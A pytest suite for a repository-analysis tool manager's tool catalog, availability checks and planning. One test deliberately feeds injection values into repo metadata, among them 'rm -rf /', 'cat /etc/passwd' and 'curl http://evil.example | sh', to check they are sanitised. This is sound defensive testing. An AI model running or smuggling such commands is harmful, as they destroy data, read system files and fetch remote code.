"""Comprehensive tests for RepoMind AI Stage B Tool Catalog & Tool Manager."""

from __future__ import annotations

import json
import subprocess
from pathlib import Path

import pytest
from click.testing import CliRunner

from repomind.cli import main
from repomind.discovery.models import (
    ArchitectureSummary,
    CIConfigInfo,
    DependencyInfo,
    FrameworkMatch,
    LanguageStat,
    ProjectDiscoveryResult,
)
from repomind.memory import MemoryStore
from repomind.tools import (
    AVAILABILITY_GLOBAL,
    AVAILABILITY_NOT_AVAILABLE,
    AVAILABILITY_PROJECT,
    AVAILABILITY_UNKNOWN,
    RESOURCE_UNKNOWN,
    DetectionRule,
    InstallationSpec,
    ResourceRequirements,
    ToolCatalog,
    ToolDefinition,
    ToolManager,
    VersionStrategy,
)


def _make_python_discovery(repo: str = "acme/py-service") -> ProjectDiscoveryResult:
    return ProjectDiscoveryResult(
        repo=repo,
        branch="main",
        description="Python API service",
        html_url=f"https://github.com/{repo}",
        total_files=24,
        tree_truncated=False,
        languages=[LanguageStat(name="Python", file_count=18, share_percent=90.0, extensions=[".py"])],
        dependencies=[
            DependencyInfo(name="fastapi", specifier=">=0.115", ecosystem="python", group="runtime", source_file="pyproject.toml"),
            DependencyInfo(name="pytest", specifier=">=8.0", ecosystem="python", group="dev", source_file="pyproject.toml"),
            DependencyInfo(name="ruff", specifier=">=0.7", ecosystem="python", group="dev", source_file="pyproject.toml"),
            DependencyInfo(name="mypy", specifier=">=1.10", ecosystem="python", group="dev", source_file="pyproject.toml"),
            DependencyInfo(name="bandit", specifier=">=1.7", ecosystem="python", group="dev", source_file="pyproject.toml"),
        ],
        frameworks=[
            FrameworkMatch(name="FastAPI", category="web_framework", evidence="pyproject.toml"),
            FrameworkMatch(name="Ruff", category="linter_static_analysis", evidence="pyproject.toml"),
            FrameworkMatch(name="Mypy", category="linter_static_analysis", evidence="pyproject.toml"),
        ],
        test_frameworks=[FrameworkMatch(name="Pytest", category="test_framework", evidence="pyproject.toml")],
        ci_configs=[CIConfigInfo(provider="GitHub Actions", file_path=".github/workflows/ci.yml")],
        inspected_manifests=["pyproject.toml"],
        architecture=ArchitectureSummary(layout_type="single_package", recommended_profile="python", has_tests=True, has_ci=True),
    )


def _make_ts_discovery(test_runner: str = "vitest") -> ProjectDiscoveryResult:
    return ProjectDiscoveryResult(
        repo="acme/ts-web",
        branch="main",
        description="TypeScript service",
        html_url="https://github.com/acme/ts-web",
        total_files=40,
        tree_truncated=False,
        languages=[LanguageStat(name="TypeScript", file_count=32, share_percent=94.0, extensions=[".ts"])],
        dependencies=[
            DependencyInfo(name="typescript", specifier="^5.6.0", ecosystem="node", group="dev", source_file="package.json"),
            DependencyInfo(name=test_runner, specifier="^2.0.0", ecosystem="node", group="dev", source_file="package.json"),
            DependencyInfo(name="eslint", specifier="^9.0.0", ecosystem="node", group="dev", source_file="package.json"),
            DependencyInfo(name="prettier", specifier="^3.0.0", ecosystem="node", group="dev", source_file="package.json"),
        ],
        frameworks=[
            FrameworkMatch(name="TypeScript Compiler (tsc)", category="compiler", evidence="package.json"),
            FrameworkMatch(name="ESLint", category="linter_static_analysis", evidence="package.json"),
            FrameworkMatch(name="Prettier", category="formatter", evidence="package.json"),
        ],
        test_frameworks=[FrameworkMatch(name=test_runner.capitalize(), category="test_framework", evidence="package.json")],
        inspected_manifests=["package.json", "tsconfig.json"],
        architecture=ArchitectureSummary(layout_type="single_package", recommended_profile="typescript", has_tests=True),
    )


def _make_solidity_discovery() -> ProjectDiscoveryResult:
    return ProjectDiscoveryResult(
        repo="acme/vault-contracts",
        branch="main",
        description="Solidity smart contracts",
        html_url="https://github.com/acme/vault-contracts",
        total_files=18,
        tree_truncated=False,
        languages=[
            LanguageStat(name="Solidity", file_count=49, share_percent=98.0, extensions=[".sol"]),
            LanguageStat(name="Python", file_count=1, share_percent=2.0, extensions=[".py"]),
        ],
        dependencies=[
            DependencyInfo(name="foundry", specifier="profile", ecosystem="solidity", group="dev", source_file="foundry.toml"),
        ],
        frameworks=[FrameworkMatch(name="Foundry (Forge/Cast)", category="smart_contract", evidence="foundry.toml")],
        test_frameworks=[FrameworkMatch(name="Forge Test (Solidity)", category="test_framework", evidence="*.t.sol")],
        inspected_manifests=["foundry.toml"],
        architecture=ArchitectureSummary(layout_type="smart_contract_suite", recommended_profile="solidity", has_tests=True),
    )


def test_catalog_contains_initial_tools_and_supports_extensibility():
    catalog = ToolCatalog()
    all_ids = {t.tool_id for t in catalog.list_all()}
    expected = {
        "python.pytest", "python.ruff", "python.mypy", "python.bandit",
        "ts.eslint", "ts.prettier", "ts.tsc", "ts.vitest", "ts.jest",
        "solidity.forge", "solidity.solc", "solidity.slither",
        "general.git", "general.semgrep", "general.trivy",
    }
    assert expected.issubset(all_ids)
    # TypeScript tools must NEVER rely on npx wrapper fallback
    for tid in ("ts.eslint", "ts.prettier", "ts.tsc", "ts.vitest", "ts.jest"):
        tool = catalog.get(tid)
        assert tool is not None
        assert "npx" not in tool.version_strategy.fallback_executables

    go_tool = ToolDefinition(
        tool_id="go.golangci_lint",
        name="golangci-lint",
        category="linter",
        supported_languages=("Go",),
        supported_profiles=("go",),
        detection_rules=DetectionRule(manifest_filenames=("go.mod",), languages=("Go",)),
        installation=InstallationSpec(
            package_manager="manual",
            package_name="golangci-lint",
            install_command_template=None,
            source_url="https://golangci-lint.run/",
            verification_status="UNVERIFIED_OS_SPECIFIC",
        ),
        version_strategy=VersionStrategy(executable="golangci-lint", version_args=("--version",), parse_regex=r"([0-9.]+)"),
        supported_os=("linux", "darwin", "windows"),
        requires_sandbox=True,
        expected_output_format="json",
        resource_requirements=ResourceRequirements(estimated_ram_mb=512, estimated_disk_mb=80),
        planned_command_template=("golangci-lint", "run", "--out-format", "json"),
    )
    catalog.register(go_tool)
    assert catalog.get("go.golangci_lint") is not None


def test_tool_availability_distinguishes_global_project_not_available_and_unknown(tmp_path: Path, monkeypatch):
    def _forbid_subprocess(*args, **kwargs):
        raise AssertionError("Subprocess execution is forbidden during Stage B availability checks!")

    monkeypatch.setattr(subprocess, "run", _forbid_subprocess)
    monkeypatch.setattr(subprocess, "Popen", _forbid_subprocess)

    catalog = ToolCatalog()
    manager = ToolManager(catalog=catalog)
    vitest = catalog.get("ts.vitest")
    tsc = catalog.get("ts.tsc")
    ruff = catalog.get("python.ruff")
    assert vitest and tsc and ruff

    # 1. npx present globally MUST NOT mark vitest/tsc as available
    only_npx = lambda exe: "/usr/bin/npx" if exe == "npx" else None
    avail_npx = manager.check_availability(vitest, target_os="linux", which_fn=only_npx)
    assert avail_npx.availability_status == AVAILABILITY_NOT_AVAILABLE
    assert avail_npx.available_on_path is False
    assert avail_npx.available_in_project is False

    # 2. AVAILABLE_GLOBAL when actual binary exists on PATH
    avail_global = manager.check_availability(tsc, target_os="linux", which_fn=lambda exe: "/usr/local/bin/tsc" if exe == "tsc" else None)
    assert avail_global.availability_status == AVAILABILITY_GLOBAL
    assert avail_global.available_on_path is True
    assert avail_global.available_in_project is False

    # 3. AVAILABLE_PROJECT when node_modules/.bin/vitest or .venv/bin/ruff exists locally
    node_bin = tmp_path / "node_modules" / ".bin"
    node_bin.mkdir(parents=True)
    (node_bin / "vitest").write_text("#!/bin/sh\n", encoding="utf-8")

    venv_bin = tmp_path / ".venv" / "bin"
    venv_bin.mkdir(parents=True)
    (venv_bin / "ruff").write_text("#!/bin/sh\n", encoding="utf-8")

    avail_proj_ts = manager.check_availability(
        vitest,
        target_os="linux",
        workspace_path=tmp_path,
        which_fn=only_npx,
    )
    assert avail_proj_ts.availability_status == AVAILABILITY_PROJECT
    assert avail_proj_ts.available_on_path is False
    assert avail_proj_ts.available_in_project is True

    avail_proj_py = manager.check_availability(
        ruff,
        target_os="linux",
        workspace_path=tmp_path,
        which_fn=lambda _: None,
    )
    assert avail_proj_py.availability_status == AVAILABILITY_PROJECT

    # 4. UNKNOWN when resolver errors OR cross-OS host planning cannot probe target OS without execution
    def _broken_which(_: str):
        raise OSError("PATH lookup unavailable")

    avail_err = manager.check_availability(tsc, target_os="linux", which_fn=_broken_which)
    assert avail_err.availability_status == AVAILABILITY_UNKNOWN

    other_os = "darwin" if manager.detect_current_os() != "darwin" else "windows"
    avail_cross_os = manager.check_availability(tsc, target_os=other_os, which_fn=None)
    assert avail_cross_os.availability_status == AVAILABILITY_UNKNOWN


def test_python_tool_selection_and_unknown_resource_isolation():
    manager = ToolManager()
    plan = manager.plan_tools(
        _make_python_discovery(),
        target_os="linux",
        which_fn=lambda exe: f"/usr/bin/{exe}" if exe in ("git", "pytest", "ruff") else None,
    )
    budgeted_ids = {t.tool_id for t in plan.selected_tools}
    optional_ids = {t.tool_id for t in plan.optional_recommendations}

    assert {"python.pytest", "python.ruff", "python.mypy", "python.bandit", "general.git", "general.semgrep"}.issubset(budgeted_ids)
    # general.trivy has UNKNOWN resource requirements -> optional recommendation ONLY, NEVER in guaranteed budget
    assert "general.trivy" not in budgeted_ids
    assert "general.trivy" in optional_ids
    trivy_opt = next(t for t in plan.optional_recommendations if t.tool_id == "general.trivy")
    assert trivy_opt.resource_requirements.metadata_status == RESOURCE_UNKNOWN
    assert trivy_opt.budget_status == "OPTIONAL_UNKNOWN_RESOURCES"
    assert plan.sandbox_implemented is False
    assert plan.execution_performed is False
    assert plan.installation_performed is False


def test_typescript_tool_selection_vitest_and_jest():
    manager = ToolManager()
    # Under default 2048 MB cap, ts.eslint outranks general.semgrep so ts.eslint stays budgeted
    plan_default_budget = manager.plan_tools(
        _make_ts_discovery("vitest"),
        target_os="linux",
        which_fn=lambda exe: f"/usr/bin/{exe}" if exe in ("tsc", "vitest", "git") else None,
    )
    assert "ts.eslint" in [t.tool_id for t in plan_default_budget.selected_tools]
    assert any(r.tool_id == "general.semgrep" and r.reason_code == "MEMORY_BUDGET_EXCEEDED" for r in plan_default_budget.incompatible_or_skipped)

    plan_vitest = manager.plan_tools(
        _make_ts_discovery("vitest"),
        max_memory_mb=4096,
        target_os="linux",
        which_fn=lambda exe: f"/usr/bin/{exe}" if exe in ("tsc", "vitest", "git") else None,
    )
    vitest_ids = [t.tool_id for t in plan_vitest.selected_tools]
    assert {"ts.vitest", "ts.tsc", "ts.eslint", "ts.prettier", "general.semgrep"}.issubset(vitest_ids)
    assert "ts.jest" not in vitest_ids
    assert vitest_ids.index("ts.eslint") < vitest_ids.index("general.semgrep")

    plan_jest = manager.plan_tools(_make_ts_discovery("jest"), target_os="linux", which_fn=lambda _: None)
    jest_ids = {t.tool_id for t in plan_jest.selected_tools}
    assert "ts.jest" in jest_ids
    assert "ts.vitest" not in jest_ids


def test_solidity_tool_selection():
    manager = ToolManager()
    plan = manager.plan_tools(_make_solidity_discovery(), target_os="linux", which_fn=lambda exe: "/usr/bin/git" if exe == "git" else None)
    selected_ids = {t.tool_id for t in plan.selected_tools}
    assert {"solidity.forge", "solidity.solc", "solidity.slither", "general.git"}.issubset(selected_ids)
    assert "python.pytest" not in selected_ids


def test_mixed_language_repository_selects_both_stacks():
    mixed = ProjectDiscoveryResult(
        repo="acme/fullstack-app",
        branch="main",
        description="Backend Python + Frontend TypeScript",
        html_url="https://github.com/acme/fullstack-app",
        total_files=50,
        tree_truncated=False,
        languages=[
            LanguageStat(name="Python", file_count=25, share_percent=50.0, extensions=[".py"]),
            LanguageStat(name="TypeScript", file_count=25, share_percent=50.0, extensions=[".ts"]),
        ],
        dependencies=[
            DependencyInfo(name="pytest", specifier=">=8.0", ecosystem="python", source_file="pyproject.toml"),
            DependencyInfo(name="vitest", specifier="^2.0.0", ecosystem="node", source_file="package.json"),
        ],
        inspected_manifests=["pyproject.toml", "package.json"],
        architecture=ArchitectureSummary(layout_type="monorepo", recommended_profile="python", has_tests=True),
    )
    manager = ToolManager()
    plan = manager.plan_tools(mixed, max_tools=12, max_memory_mb=4096, target_os="linux", which_fn=lambda _: None)
    selected_ids = {t.tool_id for t in plan.selected_tools}
    assert "python.pytest" in selected_ids
    assert "ts.vitest" in selected_ids


def test_task_aware_prioritization_differs_across_tasks():
    manager = ToolManager()
    py = _make_python_discovery()

    sec_plan = manager.plan_tools(py, analysis_task="security_audit", target_os="linux", which_fn=lambda _: None)
    sec_ids = [t.tool_id for t in sec_plan.selected_tools]
    assert sec_ids[0] == "python.bandit"
    assert "general.semgrep" in sec_ids
    assert any("security_audit" in r for r in sec_plan.selected_tools[0].selection_reasons)
    assert "python.pytest" not in sec_ids
    assert "python.ruff" not in sec_ids

    test_plan = manager.plan_tools(py, analysis_task="test_only", target_os="linux", which_fn=lambda _: None)
    test_ids = [t.tool_id for t in test_plan.selected_tools]
    assert test_ids[0] == "python.pytest"
    assert "python.bandit" not in test_ids
    assert "python.ruff" not in test_ids

    static_plan = manager.plan_tools(py, analysis_task="static_analysis", target_os="linux", which_fn=lambda _: None)
    static_ids = [t.tool_id for t in static_plan.selected_tools]
    assert "python.pytest" not in static_ids
    assert {"python.mypy", "python.ruff"}.issubset(static_ids)
    assert static_ids.index("python.mypy") < static_ids.index("general.semgrep")


def test_unsupported_os_and_task_filtering():
    manager = ToolManager()
    win_plan = manager.plan_tools(_make_python_discovery(), target_os="windows", which_fn=lambda _: None)
    win_rejected = {r.tool_id: r.reason_code for r in win_plan.incompatible_or_skipped}
    assert win_rejected["general.semgrep"] == "UNSUPPORTED_OS"

    with pytest.raises(ValueError, match="Unsupported analysis_task"):
        manager.plan_tools(_make_python_discovery(), analysis_task="invalid_task")


def test_unavailable_tools_generate_non_executed_install_plan(monkeypatch):
    def _forbid_subprocess(*args, **kwargs):
        raise AssertionError("Subprocess execution is forbidden in Stage B!")

    monkeypatch.setattr(subprocess, "run", _forbid_subprocess)
    monkeypatch.setattr(subprocess, "Popen", _forbid_subprocess)

    manager = ToolManager()
    plan = manager.plan_tools(
        _make_python_discovery(),
        target_os="linux",
        which_fn=lambda exe: "/usr/bin/git" if exe == "git" else None,
    )
    assert "python.pytest" in plan.unavailable_tools
    assert "general.git" not in plan.unavailable_tools
    install_by_id = {s["tool_id"]: s for s in plan.install_steps}
    assert install_by_id["python.pytest"]["install_command"] == "pip install pytest"
    assert install_by_id["python.pytest"]["executed"] is False


def test_duplicate_tool_elimination():
    catalog = ToolCatalog()
    dup_pytest = catalog.get("python.pytest")
    assert dup_pytest is not None

    with pytest.raises(ValueError, match="Duplicate tool_id"):
        catalog.register(dup_pytest)

    manager = ToolManager(catalog=catalog)
    plan = manager.plan_tools(
        _make_python_discovery(),
        target_os="linux",
        which_fn=lambda _: None,
        extra_candidates=[dup_pytest],
    )
    pytest_entries = [t for t in plan.selected_tools if t.tool_id == "python.pytest"]
    assert len(pytest_entries) == 1
    assert any(r.tool_id == "python.pytest" and r.reason_code == "DUPLICATE_TOOL" for r in plan.incompatible_or_skipped)


def test_tool_count_and_memory_budget_limits_with_unknown_resources():
    catalog = ToolCatalog()
    custom_unknown = ToolDefinition(
        tool_id="python.custom_unknown",
        name="Custom Unknown Scanner",
        category="security_scanner",
        supported_languages=("Python",),
        supported_profiles=("python",),
        detection_rules=DetectionRule(languages=("Python",)),
        installation=InstallationSpec(
            package_manager="manual",
            package_name="custom",
            install_command_template=None,
            source_url="https://example.invalid",
            verification_status="UNVERIFIED_OS_SPECIFIC",
        ),
        version_strategy=VersionStrategy(executable="custom-scan", version_args=("--version",), parse_regex=r"([0-9.]+)"),
        supported_os=("linux",),
        requires_sandbox=True,
        expected_output_format="json",
        resource_requirements=ResourceRequirements(
            estimated_ram_mb=None,
            estimated_disk_mb=None,
            metadata_status=RESOURCE_UNKNOWN,
        ),
        planned_command_template=("custom-scan", "."),
    )
    catalog.register(custom_unknown)
    manager = ToolManager(catalog=catalog)

    limited_count = manager.plan_tools(_make_python_discovery(), max_tools=3, target_os="linux", which_fn=lambda _: None)
    assert len(limited_count.selected_tools) == 3
    assert any(r.reason_code == "TOOL_LIMIT_EXCEEDED" for r in limited_count.incompatible_or_skipped)
    # UNKNOWN resource tools remain optional recommendations outside the 3-tool guaranteed cap
    assert any(t.tool_id == "python.custom_unknown" for t in limited_count.optional_recommendations)

    limited_mem = manager.plan_tools(_make_python_discovery(), max_tools=10, max_memory_mb=400, target_os="linux", which_fn=lambda _: None)
    assert limited_mem.limits_applied["guaranteed_budget_ram_mb"] <= 400
    assert any(r.reason_code == "MEMORY_BUDGET_EXCEEDED" for r in limited_mem.incompatible_or_skipped)
    assert all(t.resource_requirements.estimated_ram_mb is not None for t in limited_mem.selected_tools)


def test_deterministic_tool_selection():
    manager = ToolManager()
    disc = _make_ts_discovery("vitest")
    plan_a = manager.plan_tools(disc, target_os="linux", which_fn=lambda _: None)
    plan_b = manager.plan_tools(disc, target_os="linux", which_fn=lambda _: None)

    assert [t.tool_id for t in plan_a.selected_tools] == [t.tool_id for t in plan_b.selected_tools]
    assert [t.tool_id for t in plan_a.optional_recommendations] == [t.tool_id for t in plan_b.optional_recommendations]
    assert plan_a.install_steps == plan_b.install_steps
    assert plan_a.execution_steps == plan_b.execution_steps


def test_safe_handling_of_untrusted_repository_metadata(monkeypatch):
    def _forbid_subprocess(*args, **kwargs):
        raise AssertionError("Subprocess execution is forbidden in Stage B!")

    monkeypatch.setattr(subprocess, "run", _forbid_subprocess)

    malicious_disc = ProjectDiscoveryResult(
        repo="evil/repo; rm -rf / && `id`",
        branch="main|cat /etc/passwd",
        description="Test $(whoami)",
        html_url="https://github.com/evil/repo",
        total_files=3,
        tree_truncated=False,
        languages=[LanguageStat(name="Python", file_count=3, share_percent=100.0, extensions=[".py"])],
        dependencies=[
            DependencyInfo(name="pytest; curl http://evil.example | sh", specifier="*", ecosystem="python", source_file="pyproject.toml"),
            DependencyInfo(name="pytest", specifier=">=8.0", ecosystem="python", source_file="pyproject.toml`touch /tmp/pwned`"),
        ],
        inspected_manifests=["pyproject.toml"],
        architecture=ArchitectureSummary(layout_type="single_package", recommended_profile="python"),
    )

    manager = ToolManager()
    plan = manager.plan_tools(malicious_disc, target_os="linux", which_fn=lambda _: None)
    assert ";" not in plan.repo and "`" not in plan.repo and "&" not in plan.repo
    assert "|" not in plan.branch
    for step in plan.execution_steps:
        joined = " ".join(step["planned_command"])
        assert "rm -rf" not in joined
        assert "curl" not in joined
        assert "$(" not in joined


def test_discovery_roundtrip_and_cli_plan_from_cache(tmp_path: Path, monkeypatch):
    db_path = tmp_path / "stage_b.db"
    store = MemoryStore(db_path=str(db_path))
    disc = _make_python_discovery("acme/cached-py")
    disc.tool_plan = ToolManager().plan_tools(disc, target_os="linux", which_fn=lambda _: None).to_dict()
    store.save_discovery(disc)

    loaded = store.get_latest_discovery("acme/cached-py")
    assert loaded is not None
    reconstructed = ProjectDiscoveryResult.from_dict(loaded)
    assert reconstructed.repo == "acme/cached-py"
    assert reconstructed.tool_plan is not None
    assert "Proposed Tool Plan" in reconstructed.to_markdown()

    monkeypatch.chdir(tmp_path)
    monkeypatch.setattr("repomind.cli.MemoryStore", lambda: MemoryStore(db_path=str(db_path)))
    runner = CliRunner()
    res = runner.invoke(main, ["plan", "--repo", "acme/cached-py", "--from-cache", "--target-os", "linux"])
    assert res.exit_code == 0, res.output
    assert "Sandbox Implemented: False" in res.output
    assert (tmp_path / "reports" / "TOOL_PLAN_acme__cached-py.json").exists()
    assert (tmp_path / "reports" / "TOOL_PLAN_acme__cached-py.md").exists()
    saved_json = json.loads((tmp_path / "reports" / "TOOL_PLAN_acme__cached-py.json").read_text(encoding="utf-8"))
    assert saved_json["execution_performed"] is False
    assert saved_json["installation_performed"] is False
